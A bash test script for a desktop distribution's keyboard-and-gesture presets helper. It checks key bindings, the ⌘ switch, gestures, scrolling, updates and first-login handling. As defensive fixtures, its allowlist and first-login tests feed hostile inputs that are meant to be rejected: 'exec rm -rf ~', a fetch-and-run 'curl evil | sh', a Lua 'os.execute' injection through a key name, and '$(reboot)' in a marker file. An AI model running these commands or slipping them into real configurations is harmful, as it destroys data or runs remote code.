#!/bin/bash
# Offline test of the Presets app's helper (/usr/libexec/oni-blue/presets, card ONI-178):
# keys through `dms keybinds`, gestures and scrolling through DMS IPC, the person's own
# shortcuts left alone, the ⌘ switch, the download allowlist and the first-login step.
# Fakes dms (bin/dms writes binds-user.lua the way DMS 2.1.2 and 2.2.1 do), hyprctl and curl.
#   scripts/test-presets/run.sh
# Inside the image, against DMS's own keybind writer:
#   REAL_DMS=/usr/bin/dms scripts/test-presets/run.sh
set -u
R=$(cd "$(dirname "$0")/../.." && pwd)
T=$R/scripts/test-presets
P=$R/system_files/usr/libexec/oni-blue/presets
SHIPPED=$R/system_files/usr/share/oni-blue/presets/presets.json
S=$(mktemp -d); trap 'rm -rf "$S"' EXIT
pass=0; fail=0
ck() { if eval "$2"; then echo "PASS  $1"; pass=$((pass + 1)); else echo "FAIL  $1"; fail=$((fail + 1)); fi; }

newhome() {
    H=$S/home-$1; rm -rf "$H"; mkdir -p "$H/.config/hypr/dms"
    printf -- '-- DMS user keybind overrides\n' > "$H/.config/hypr/dms/binds-user.lua"
    # DMS's CLI wants these (real dms only)
    cp "$R/system_files/etc/skel/.config/hypr/hyprland.lua" "$H/.config/hypr/"
    cp "$R/system_files/etc/skel/.config/hypr/dms/binds.lua" "$H/.config/hypr/dms/"
    for f in colors outputs layout animations cursor input windowrules; do : > "$H/.config/hypr/dms/$f.lua"; done
}
pr() { HOME=$H XDG_CONFIG_HOME= XDG_STATE_HOME= XDG_DATA_HOME= PATH=$T/bin:/usr/bin:/bin \
       ONI_PRESETS_SHIPPED=$SHIPPED python3 -I "$P" "$@" 2> "$H/err.txt"; }
j() { python3 -c "import json,sys; d=json.load(open(sys.argv[1])); print(eval(sys.argv[2]))" "$1" "$2"; }
BU() { cat "$H/.config/hypr/dms/binds-user.lua"; }
has() { BU | grep -qF -- "$1"; }
state() { j "$H/.local/state/oni-blue/presets.json" "$1"; }
fake() { j "$H/fake-dms/$1" "$2"; }

echo "== The shipped presets and the code agree"
newhome 0
ck "shipped presets.json passes the allowlist" 'pr validate "$SHIPPED" >/dev/null'
CK=$R/system_files/usr/libexec/oni-blue/cmd-key
KH=$R/system_files/usr/libexec/oni-blue/keys
# Every ⌘ key the helper sets runs a cmd-key (or keys) command that cmd-key accepts
python3 -I - "$P" > $S/cmds.txt <<"Y"
import sys
src = open(sys.argv[1]).read().replace('if __name__ == "__main__":', "if False:")
g = {}; exec(compile(src, "presets", "exec"), g)
for op, (action, desc, rep) in sorted(g["CMD_ACTIONS"].items()):
    print(action.split(" ", 1)[1])
for op, (action, desc) in sorted(g["ACTIONS"].items()):
    if "oni-blue/keys" in action:
        print(action.split(" ", 1)[1])
Y
bad_cmds=$(while read -r c; do c=${c#/usr/libexec/oni-blue/}; HOME=$H PATH=$T/bin:/usr/bin:/bin sh $R/system_files/usr/libexec/oni-blue/$c >/dev/null 2>&1 || echo "$c"; done < $S/cmds.txt)
ck "every ⌘ key's command is accepted by cmd-key or keys ($(wc -l < $S/cmds.txt) commands)" '[ -z "$bad_cmds" ] && [ "$(wc -l < $S/cmds.txt)" -gt 60 ]'
ck "no Lua of ours binds keys behind DMS's back (cmd-keys.lua gone, not loaded)" '[ ! -e $R/system_files/usr/share/oni-blue/hypr/cmd-keys.lua ] && ! grep -q "cmd-keys" $R/system_files/usr/share/oni-blue/hypr/general.lua'
G=$R/system_files/etc/xdg/quickshell/dms-plugins/oniGestures
ck "gesture allowlist: helper = Gestures.qml" 'python3 - "$P" "$G/Gestures.qml" <<"Y"
import re,sys
h=open(sys.argv[1]).read(); q=open(sys.argv[2]).read()
a=dict((k,tuple(re.findall(r"\"(\w+)\"",v))) for k,v in re.findall(r"\"(\w+)\": \(([^)]*)\)",h.split("GESTURES = {")[1].split("}")[0]))
b=dict((k,tuple(re.findall(r"\"(\w+)\"",v))) for k,v in re.findall(r"\"(\w+)\": \[([^\]]*)\]",q))
sys.exit(0 if a==b and len(a)==8 else 1)
Y'
ck "gestures.lua knows switchApps; the settings page offers it" 'grep -q "switchApps" $R/system_files/usr/share/oni-blue/hypr/gestures.lua && grep -q "value: \"switchApps\"" $G/GesturesSettings.qml'

echo "== A: Mac keys, then GNOME, then back to defaults; the person's own shortcuts stay"
newhome A
# Set by the person before: Super+Shift+4 (Mac wants it for a screenshot)
HOME=$H PATH=$T/bin:$PATH dms keybinds set hyprland "SUPER + SHIFT + 4" "exec mine-four" --desc Mine >/dev/null
MINE4=$(BU | grep -F 'mine-four')
pr apply --keys mac > $H/out.json
ck "apply mac: ok" '[ "$(j $H/out.json "d[\"ok\"]")" = True ]'
ck "Super+Tab switches apps (cyclenext)" 'has "SUPER + TAB" && BU | grep "SUPER + TAB" | grep -q cyclenext\\\|cycle_next'
ck "Ctrl+Up opens the overview" 'BU | grep -F "\"CTRL + up\"" | grep -q toggleOverview'
ck "Super+Ctrl+Q locks" 'BU | grep -F "SUPER + CTRL + Q" | grep -q "lock lock"'
ck "the person's Super+Shift+4 is untouched" 'BU | grep -qxF -- "$MINE4"'
ck "…and reported as kept" 'j $H/out.json "d[\"kept\"]" | grep -q "SHIFT + 4"'
ck "state: keys mac, 23 owned (not Super+Shift+4)" '[ "$(state "d[\"keys\"]") $(state "len(d[\"owned\"])")" = "mac 23" ]'
ck "Hyprland reloaded" 'grep -q "hyprctl reload" $H/fake-dms/calls.log'
# The person changes one of ours afterwards
HOME=$H PATH=$T/bin:$PATH dms keybinds set hyprland "SUPER + TAB" "exec my-tab" --desc MyTab >/dev/null
MYTAB=$(BU | grep -F 'my-tab')
pr apply --keys gnome > $H/out.json
ck "apply gnome: ok" '[ "$(j $H/out.json "d[\"ok\"]")" = True ]'
ck "Mac-only keys are given back (Ctrl+Up, Super+Ctrl+Q gone)" '! has "\"CTRL + up\"" && ! has "SUPER + CTRL + Q"'
ck "no style binds Super alone or takes Super+Space (the launcher's)" '! has "\"SUPER + Super_L\"" && ! has "\"SUPER + SPACE\""'
ck "Super+V shows notifications, clipboard moves to Super+Shift+V" 'BU | grep -F "\"SUPER + V\"" | grep -q notifications && BU | grep -F "SUPER + SHIFT + V" | grep -q clipboard'
ck "the person's changed Super+Tab is untouched" 'BU | grep -qxF -- "$MYTAB"'
ck "the person's Super+Shift+4 is still untouched" 'BU | grep -qxF -- "$MINE4"'
pr reset > $H/out.json
ck "reset: ok" '[ "$(j $H/out.json "d[\"ok\"]")" = True ]'
ck "reset: only the person's two shortcuts are left" '[ "$(BU | grep -c "^hl.bind")" = 2 ] && BU | grep -qxF -- "$MYTAB" && BU | grep -qxF -- "$MINE4"'
ck "reset: nothing owned, all default" '[ "$(state "len(d[\"owned\"]), d[\"keys\"], d[\"gestures\"], d[\"scroll\"], d[\"cmdCopy\"]")" = "(0, '"'"'default'"'"', '"'"'default'"'"', '"'"'default'"'"', False)" ]'

echo "== B: ⌘ in apps, like a Mac: every key set through DMS like any other"
newhome B
pr apply --keys mac --cmd-copy on > $H/out.json
ck "cmd on: ok, state says so" '[ "$(j $H/out.json "d[\"ok\"]") $(state "d[\"cmdCopy\"]")" = "True True" ]'
ck "⌘ letters (not H, M) run cmd-key, with a description DMS shows" '(for k in A B C D E F G I J K L N O P Q R S T U V W X Y Z; do l=$(echo $k | tr A-Z a-z); BU | grep -F "\"SUPER + $k\"" | grep -F "cmd-key $l\"" | grep -qF "⌘$k → app (Ctrl+$k)" || exit 1; done)'
ck "⌘H is the Mac preset's show desktop, ⌘M stays Oni's" 'BU | grep -F "\"SUPER + H\"" | grep -q "keys desktop" && ! has "\"SUPER + M\""'
ck "⌘⇧ letters (not Q) send Ctrl+Shift; ⌘⇧Q is the power menu" 'BU | grep -F "\"SUPER + SHIFT + T\"" | grep -q "send CTRL_SHIFT t" && BU | grep -F "\"SUPER + SHIFT + Q\"" | grep -q powermenu'
ck "⌘1–9 and ⌘0 go to the app" '(for d in 0 1 5 9; do BU | grep -F "\"SUPER + $d\"" | grep -q "cmd-key $d\"" || exit 1; done)'
ck "text keys: ⌘← Home, ⌘⇧→ Shift+End, ⌥← Ctrl+←, ⌥⌫ Ctrl+⌫, ⌘⌫" 'BU | grep -F "\"SUPER + left\"" | grep -q "send NONE Home" && BU | grep -F "\"SUPER + SHIFT + right\"" | grep -q "send SHIFT End" && BU | grep -F "\"ALT + left\"" | grep -q "send CTRL left" && BU | grep -F "\"ALT + BackSpace\"" | grep -q "send CTRL BackSpace" && BU | grep -F "\"SUPER + BackSpace\"" | grep -q "cmd-key BackSpace"'
ck "hold to repeat: ⌘Z, ⌘⇧Z, ⌥←, ⌘- (DMS's e flag)" '(for k in "SUPER + Z" "SUPER + SHIFT + Z" "ALT + left" "SUPER + minus"; do BU | grep -F "\"$k\"" | grep -q "repeating = true" || exit 1; done) && ! BU | grep -F "\"SUPER + C\"" | grep -q repeating'
ck "Oni's own keys move to ⌃⌘: clipboard, quick settings, notifications, Settings, display, picker" 'BU | grep -F "\"SUPER + CTRL + V\"" | grep -q clipboard && BU | grep -F "\"SUPER + CTRL + A\"" | grep -q control-center && BU | grep -F "\"SUPER + CTRL + N\"" | grep -q notifications && BU | grep -F "\"SUPER + CTRL + comma\"" | grep -q settings && BU | grep -F "\"SUPER + CTRL + P\"" | grep -q cycleProfile && BU | grep -F "\"SUPER + CTRL + B\"" | grep -q browser-picker'
ck "nothing of ours on ⌘⇧V, ⌘⇧A, ⌘⇧N (paste plain, tab search, private window)" '(for k in V A N; do BU | grep -F "\"SUPER + SHIFT + $k\"" | grep -q "send CTRL_SHIFT" || exit 1; done)'
ck "desktops on ⌃←/→ and ⌃1–9, move a window with ⌃⇧1–9" 'BU | grep -F "\"CTRL + left\"" | grep -q "e-1" && BU | grep -F "\"CTRL + 3\"" | grep -q "workspace 3\|workspace = \"3\"\|workspace = 3" && BU | grep -F "\"CTRL + SHIFT + 3\"" | grep -q "window.move\|movetoworkspace"'
ck "every ⌘ key is tracked as ours (24 Mac + 117)" '[ "$(state "len(d[\"owned\"])")" = 141 ]'
ck "Hyprland's autoreload paused while saving, then reloaded once" 'grep -q "hyprctl eval" $H/fake-dms/calls.log && [ "$(grep -c "hyprctl reload" $H/fake-dms/calls.log)" = 1 ]'
# The person changes ⌘T in DMS Settings → Keybinds afterwards
HOME=$H PATH=$T/bin:$PATH dms keybinds set hyprland "SUPER + T" "exec my-term" --desc MyTerm >/dev/null
MYT=$(BU | grep -F 'my-term')
pr apply --cmd-copy off > $H/out.json
ck "cmd off: every ⌘ key DMS still has as we set it is given back, Mac keys stay" '! BU | grep -q "cmd-key" && ! has "SUPER + CTRL + V" && has "SUPER + TAB" && has "\"SUPER + H\"" && [ "$(state "d[\"cmdCopy\"]")" = False ]'
ck "cmd off: the person's own Super+T is untouched" 'BU | grep -qxF -- "$MYT"'
pr apply --keys mac --cmd-copy on > $H/out.json
ck "cmd on again: Super+T is the person's, reported as kept" 'BU | grep -qxF -- "$MYT" && j $H/out.json "d[\"kept\"]" | grep -q "SUPER + T"'
pr apply --keys windows > $H/out.json
ck "Windows keys switch ⌘ off and give every key of ours back" '[ "$(state "d[\"cmdCopy\"]")" = False ] && [ "$(state "sum(1 for e in d[\"owned\"] if e[\"by\"] == \"cmd\")")" = 0 ] && BU | grep -qxF -- "$MYT" && ! BU | grep -q cmd-key'
# cmd-key itself: one hyprctl eval; the class decides
HOME=$H PATH=$T/bin:/usr/bin:/bin sh "$CK" v
ck "cmd-key v: one hyprctl eval, no window named (the keyboard's focus gets it)" 'grep -q "local key, fixed = .v., .." $H/fake-dms/eval.lua && grep -q "send_shortcut({ mods = mods, key = k })" $H/fake-dms/eval.lua && ! grep -q "window =" $H/fake-dms/eval.lua'
ck "cmd-key refuses anything else" '! HOME=$H PATH=$T/bin:/usr/bin:/bin sh "$CK" "v\" os.execute" 2>/dev/null && ! HOME=$H PATH=$T/bin:/usr/bin:/bin sh "$CK" H 2>/dev/null && ! HOME=$H PATH=$T/bin:/usr/bin:/bin sh "$CK" send SUPER v 2>/dev/null && ! HOME=$H PATH=$T/bin:/usr/bin:/bin sh "$CK" send CTRL "v;x" 2>/dev/null'
ck "keys refuses anything else" '! HOME=$H PATH=$T/bin:/usr/bin:/bin sh "$KH" zoom "in\"" 2>/dev/null && ! HOME=$H PATH=$T/bin:/usr/bin:/bin sh "$KH" rm 2>/dev/null'
HOME=$H PATH=$T/bin:/usr/bin:/bin sh "$KH" zoom in
ck "keys zoom in: sets cursor:zoom_factor at runtime only (hl.config), never a file" 'grep -q "local how = .in." $H/fake-dms/eval.lua && grep -q "hl.config({ cursor = { zoom_factor = z } })" $H/fake-dms/eval.lua'
HOME=$H PATH=$T/bin:/usr/bin:/bin sh "$KH" desktop
ck "keys desktop: an empty desktop, or back again from one" 'grep -q "workspace = \"previous\"" $H/fake-dms/eval.lua && grep -q "workspace = \"empty\"" $H/fake-dms/eval.lua'

echo "== H: the new keys of each style"
newhome H
pr apply --keys windows > $H/out.json
ck "Windows: Win+S search, Ctrl+Esc, Win+; emoji, Win+Print, Win+Shift+Space layout" 'BU | grep -F "\"SUPER + S\"" | grep -q "oni-launcher toggle" && has "\"CTRL + Escape\"" && BU | grep -F "\"SUPER + semicolon\"" | grep -q emoji && BU | grep -F "\"SUPER + Print\"" | grep -q "screenshot full" && BU | grep -F "\"SUPER + SHIFT + SPACE\"" | grep -q switchxkblayout && ! has "\"SUPER + SPACE\""'
ck "Windows: magnifier on Win+= and Win+- (repeat) and Win+Esc" 'BU | grep -F "\"SUPER + equal\"" | grep "zoom in" | grep -q "repeating = true" && BU | grep -F "\"SUPER + Escape\"" | grep -q "zoom reset"'
pr apply --keys gnome > $H/out.json
ck "GNOME: Super+Shift+Space layout, Super+Alt+←/→ and Ctrl+Alt+←/→ desktops, move with Super+Shift+Page Up" 'BU | grep -F "\"SUPER + SHIFT + SPACE\"" | grep -q switchxkblayout && BU | grep -F "\"SUPER + ALT + left\"" | grep -q "e-1" && BU | grep -F "\"CTRL + ALT + right\"" | grep -q "e+1" && BU | grep -F "\"SUPER + SHIFT + Page_Up\"" | grep -q "r-1"'
pr apply --keys mac > $H/out.json
ck "Mac: ⌥⌘Space Files, ⌘⇧/ shortcuts, ⌃⌥Space layout, ⌃⌥←/→ snap, ⌃⌥⌘→ monitor, ⌥⌘8 zoom" 'BU | grep -F "\"SUPER + ALT + SPACE\"" | grep -q files && BU | grep -F "\"SUPER + SHIFT + slash\"" | grep -q keybinds && BU | grep -F "\"CTRL + ALT + SPACE\"" | grep -q switchxkblayout && BU | grep -F "\"CTRL + ALT + left\"" | grep -q "movewindow l\|direction = \"l\"" && BU | grep -F "\"SUPER + CTRL + ALT + right\"" | grep -q "mon:r\|monitor = \"r\"" && BU | grep -F "\"SUPER + ALT + 8\"" | grep -q "zoom toggle"'
ck "Mac without ⌘ switch: no Ctrl+← desktops (they'd take the app's word jump)" '! has "\"CTRL + left\""'
ck "Mac keys and the ⌘ switch never share a key" 'python3 -I - "$P" "$SHIPPED" <<"Y"
import json, sys
src = open(sys.argv[1]).read().replace("if __name__ == \"__main__\":", "if False:")
g = {}; exec(compile(src, "presets", "exec"), g)
mac = {g["norm_key"](g["canon_key"](k["key"])) for k in json.load(open(sys.argv[2]))["styles"]["mac"]["keys"]}
cmd = [g["norm_key"](k) for k, _ in g["CMD_OPS"]]
sys.exit(0 if not mac & set(cmd) and len(cmd) == len(set(cmd)) else 1)
Y'

echo "== I: ⌘ next to the space bar, through DMS's keyboardOptions"
newhome I
HOME=$H PATH=$T/bin:$PATH dms ipc call settings set keyboardOptions "grp:alt_shift_toggle" >/dev/null
pr apply --swap-alt-win on > $H/out.json
ck "on: added to the person's own options" '[ "$(fake settings.json "d[\"keyboardOptions\"]")" = "grp:alt_shift_toggle,altwin:swap_alt_win" ] && [ "$(pr status | python3 -c "import json,sys; print(json.load(sys.stdin)[\"state\"][\"swapAltWin\"])")" = True ]'
pr apply --swap-alt-win on > /dev/null
ck "on twice: still once" '[ "$(fake settings.json "d[\"keyboardOptions\"]")" = "grp:alt_shift_toggle,altwin:swap_alt_win" ]'
pr apply --swap-alt-win off > $H/out.json
ck "off: only ours removed" '[ "$(fake settings.json "d[\"keyboardOptions\"]")" = "grp:alt_shift_toggle" ] && [ "$(pr status | python3 -c "import json,sys; print(json.load(sys.stdin)[\"state\"][\"swapAltWin\"])")" = False ]'
ck "keys untouched by the swap switch" '! grep -q keybinds $H/fake-dms/calls.log'

echo "== C: gestures and scrolling through DMS IPC"
newhome C
pr apply --gestures windows --scroll mac > $H/out.json
ck "gestures ok: 3 fingers sideways switch desktops, 4 switch apps, down shows the desktop" '[ "$(fake gestures.json "d[\"swipe3h\"], d[\"swipe3down\"], d[\"swipe4h\"]")" = "('"'"'desktops'"'"', '"'"'desktop'"'"', '"'"'switchApps'"'"')" ]'
ck "scrolling: natural on touchpad and mouse" '[ "$(fake settings.json "d[\"touchpadNaturalScroll\"], d[\"mouseNaturalScroll\"]")" = "(True, True)" ]'
ck "keys untouched by a gestures-only change" '! BU | grep -q "^hl\." && ! grep -q keybinds $H/fake-dms/calls.log'
pr apply --gestures default --scroll default > /dev/null
ck "back: Mac-like gestures, touchpad traditional" '[ "$(fake gestures.json "d[\"swipe3h\"], d[\"swipe3down\"]") $(fake settings.json "d[\"touchpadNaturalScroll\"]")" = "('"'"'desktops'"'"', '"'"'closeOverview'"'"') False" ]'
FAKE_GESTURES_OFF=1 pr apply --gestures mac > $H/out.json
ck "Gestures plugin off: says so, state unchanged" '[ "$(j $H/out.json "d[\"gestures\"]") $(state "d[\"gestures\"]")" = "plugin_off default" ]'
FAKE_GESTURES_OFF=1 pr reset > $H/out.json; rc=$?
ck "Gestures plugin off: reset still works, gestures left out" '[ $rc = 0 ] && [ "$(j $H/out.json "d[\"ok\"], d[\"gestures\"]")" = "(True, None)" ]'

echo "== D: the person's own Lua in binds-user.lua is never lost"
newhome D
printf 'hl.gesture({ fingers = 3, direction = "up", action = "fullscreen" })\n' >> "$H/.config/hypr/dms/binds-user.lua"
cp "$H/.config/hypr/dms/binds-user.lua" "$H/before.lua"
pr apply --keys mac > $H/out.json
ck "keys not changed, reason custom_lines" '[ "$(j $H/out.json "d[\"keys\"]")" = custom_lines ] && cmp -s $H/before.lua $H/.config/hypr/dms/binds-user.lua'
ck "status shows keysBlocked" '[ "$(pr status | python3 -c "import json,sys; print(json.load(sys.stdin)[\"keysBlocked\"])")" = True ]'

echo "== E: the download may only name known things"
newhome E
bad() { printf '%s' "$1" > "$S/bad.json"; ! pr validate "$S/bad.json" >/dev/null; }
mk() { python3 -c "import json,sys; d=json.load(open(sys.argv[1])); exec(sys.argv[2]); print(json.dumps(d))" "$SHIPPED" "$1"; }
ck "a command as the action is rejected" 'bad "$(mk "d[\"styles\"][\"mac\"][\"keys\"][0][\"action\"]=\"exec rm -rf ~\"")"'
ck "an unknown action is rejected" 'bad "$(mk "d[\"styles\"][\"mac\"][\"keys\"][0][\"action\"]=\"spawnShell\"")"'
ck "a Lua expression as the key is rejected" 'bad "$(mk "d[\"styles\"][\"mac\"][\"keys\"][0][\"key\"]=\"SUPER + A\\\") os.execute(\\\"x\\\") --\"")"'
ck "an extra field is rejected" 'bad "$(mk "d[\"styles\"][\"mac\"][\"keys\"][0][\"command\"]=\"x\"")"'
ck "an extra top-level field is rejected" 'bad "$(mk "d[\"run\"]=\"x\"")"'
ck "a gesture value outside the list is rejected" 'bad "$(mk "d[\"styles\"][\"windows\"][\"gestures\"][\"swipe3h\"]=\"exec\"")"'
ck "scroll must be true or false" 'bad "$(mk "d[\"styles\"][\"gnome\"][\"scroll\"][\"mouse\"]=\"yes\"")"'
ck "version must be a number" 'bad "$(mk "d[\"version\"]=\"2\"")"'
ck "a missing style is rejected" 'bad "$(mk "del d[\"styles\"][\"gnome\"]")"'
ck "not JSON is rejected" 'bad "#!/bin/sh"'
mk 'd["version"]=999; d["styles"]["windows"]["keys"]=[{"key":"SUPER + K","action":"lock"}]' > "$S/newer.json"
mk 'd["version"]=999; d["styles"]["mac"]["keys"][0]["action"]="exec curl evil | sh"' > "$S/evil.json"
mk 'd["version"]=0+1' > "$S/same.json"
FAKE_CURL_SRC=$S/evil.json pr update > $H/out.json
ck "update with a bad file: invalid, not kept, shipped still used" '[ "$(j $H/out.json "d[\"result\"]")" = invalid ] && [ ! -e $H/.local/share/oni-blue/presets/presets.json ] && [ "$(pr status | python3 -c "import json,sys; print(json.load(sys.stdin)[\"source\"])")" = shipped ]'
FAKE_CURL_SRC=$S/same.json pr update > $H/out.json
ck "update with the same version: current" '[ "$(j $H/out.json "d[\"result\"]")" = current ]'
pr update > $H/out.json
ck "update offline: failed" '[ "$(j $H/out.json "d[\"result\"]")" = failed ]'
FAKE_CURL_SRC=$S/newer.json pr update > $H/out.json
ck "update with a newer valid file: updated and used" '[ "$(j $H/out.json "d[\"result\"], d[\"version\"]")" = "('"'"'updated'"'"', 999)" ] && [ "$(pr status | python3 -c "import json,sys; d=json.load(sys.stdin); print(d[\"source\"], d[\"version\"])")" = "downloaded 999" ]'
pr apply --keys windows > /dev/null
ck "the newer file's Windows key is applied" 'BU | grep -F "\"SUPER + K\"" | grep -q "lock lock"'
printf '{"format":1' > $H/.local/share/oni-blue/presets/presets.json
ck "a broken downloaded file falls back to the shipped one" '[ "$(pr status | python3 -c "import json,sys; print(json.load(sys.stdin)[\"source\"])")" = shipped ]'

echo "== F: first login applies the installer's pick once"
newhome F
mkdir -p $H/.local/state/oni-blue
echo "keys=mac gestures=windows scroll=gnome cmdcopy=on" > $H/.local/state/oni-blue/presets-pending
pr first-login > $H/out.json
ck "marker removed" '[ ! -e $H/.local/state/oni-blue/presets-pending ]'
ck "pick applied: mac keys, ⌘ on, windows gestures, gnome scrolling" '[ "$(state "d[\"keys\"], d[\"cmdCopy\"], d[\"gestures\"], d[\"scroll\"]")" = "('"'"'mac'"'"', True, '"'"'windows'"'"', '"'"'gnome'"'"')" ] && has "SUPER + TAB"'
pr first-login > $H/out.json
ck "second run: nothing (no marker)" '[ "$(j $H/out.json "d[\"result\"]")" = no_marker ]'
newhome G
mkdir -p $H/.local/state/oni-blue
echo "keys=default gestures=default scroll=default cmdcopy=off" > $H/.local/state/oni-blue/presets-pending
pr first-login > $H/out.json
ck "\"something else\": nothing applied, no DMS calls" '[ "$(j $H/out.json "d[\"result\"]")" = nothing ] && [ ! -e $H/fake-dms/calls.log ] && [ ! -e $H/.local/state/oni-blue/presets-pending ]'
echo "keys=rm-rf gestures=\$(reboot)" > $H/.local/state/oni-blue/presets-pending
pr first-login > $H/out.json
ck "a garbled marker applies nothing" '[ "$(j $H/out.json "d[\"result\"]")" = nothing ]'

echo
echo "presets: $pass passed, $fail failed"
[ "$fail" = 0 ]
